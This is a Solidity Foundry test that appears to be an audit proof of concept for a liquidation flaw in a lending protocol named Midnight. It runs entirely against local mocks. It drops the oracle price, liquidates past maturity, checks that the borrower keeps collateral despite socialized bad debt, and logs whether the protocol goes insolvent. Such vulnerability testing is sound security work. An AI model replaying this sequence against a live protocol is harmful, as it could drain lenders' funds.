// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./BaseTest.sol";
import {IMidnight, Market, Offer, CollateralParams} from "../src/interfaces/IMidnight.sol";
import {UtilsLib} from "../src/libraries/UtilsLib.sol";

contract LiquidationProfitPOC is BaseTest {
    using UtilsLib for uint256;

    Market internal market;
    bytes32 internal id;

    function setUp() public override {
        super.setUp();

        market.loanToken = address(loanToken);
        market.maturity = vm.getBlockTimestamp() + 1000;
        
        uint256 lltv = 0.77e18;
        uint256 maxLifVal = maxLif(lltv, 0.25e18);

        market.collateralParams.push(CollateralParams({
            token: address(collateralToken1),
            lltv: lltv,
            maxLif: maxLifVal,
            oracle: address(oracle1)
        }));
        market.collateralParams = sortCollateralParams(market.collateralParams);
        market.rcfThreshold = 0;

        id = midnight.touchMarket(market);
    }

    function testCritical_liquidationProfit() public {
        address borrower = makeAddr("borrower");
        address lender   = makeAddr("lender");
        address liquidator = makeAddr("liquidator");

        uint256 collateralAmt = 100e18;
        uint256 debtAmt = 77e18; // Exactly max debt at price 1.0

        deal(address(loanToken), lender, debtAmt);
        vm.startPrank(lender);
        loanToken.approve(address(midnight), type(uint256).max);
        Offer memory offer;
        offer.market = market;
        offer.buy = true;
        offer.maker = lender;
        offer.ratifier = address(dummyRatifier);
        offer.tick = MAX_TICK;
        offer.maxUnits = uint128(debtAmt);
        offer.expiry = type(uint32).max;
        midnight.setIsAuthorized(address(dummyRatifier), true, lender);
        vm.stopPrank();

        // 1. Borrower supplies 100e18 collateral and borrows 77e18 tokens (Healthy)
        deal(address(collateralToken1), borrower, collateralAmt);
        vm.startPrank(borrower);
        collateralToken1.approve(address(midnight), collateralAmt);
        midnight.supplyCollateral(market, 0, collateralAmt, borrower);
        midnight.take(offer, hex"", debtAmt, borrower, borrower, address(0), hex"");
        vm.stopPrank();

        // 2. Price drops to 0.8. 
        Oracle(market.collateralParams[0].oracle).setPrice(0.8e36);

        // 3. Warp to maturity + 1. 
        vm.warp(market.maturity + 1);

        // 4. Liquidator liquidates the position
        uint256 currentPrice = 0.8e36;
        uint256 maxLifVal = market.collateralParams[0].maxLif;
        uint256 assumedRecoverable = collateralAmt.mulDivUp(currentPrice, ORACLE_PRICE_SCALE).mulDivUp(WAD, maxLifVal);
        uint256 expectedBadDebt = debtAmt > assumedRecoverable ? debtAmt - assumedRecoverable : 0;
        emit log_named_uint("Expected Bad Debt", expectedBadDebt);

        deal(address(loanToken), liquidator, debtAmt);
        vm.startPrank(liquidator);
        loanToken.approve(address(midnight), type(uint256).max);
        
        uint256 toRepay = debtAmt - expectedBadDebt;
        midnight.liquidate(market, 0, 0, toRepay, borrower, true, liquidator, address(0), hex"");
        vm.stopPrank();

        // 5. Final state check
        uint256 borrowerFinalCollateral = midnight.collateral(id, borrower, 0);
        uint128 finalDebt = midnight.debtOf(id, borrower);
        uint256 withdrawableAfter = midnight.withdrawable(id);
        uint256 totalUnitsAfter = midnight.totalUnits(id);

        emit log_named_uint("Borrower Final Collateral", borrowerFinalCollateral);
        emit log_named_uint("Borrower Final Debt", uint256(finalDebt));
        emit log_named_uint("Total Units After", totalUnitsAfter);
        emit log_named_uint("Withdrawable After", withdrawableAfter);

        assertEq(finalDebt, 0, "Borrower should have no debt");
        assertGt(borrowerFinalCollateral, 0, "Borrower should have retained collateral despite socialized loss");
        
        // Solvency check
        if (withdrawableAfter < totalUnitsAfter) {
            emit log_string("INSOLVENCY DETECTED: Withdrawable < Total Units");
        } else {
            emit log_string("SOLVENT: Protocol has enough tokens to cover remaining credit.");
        }
    }
}
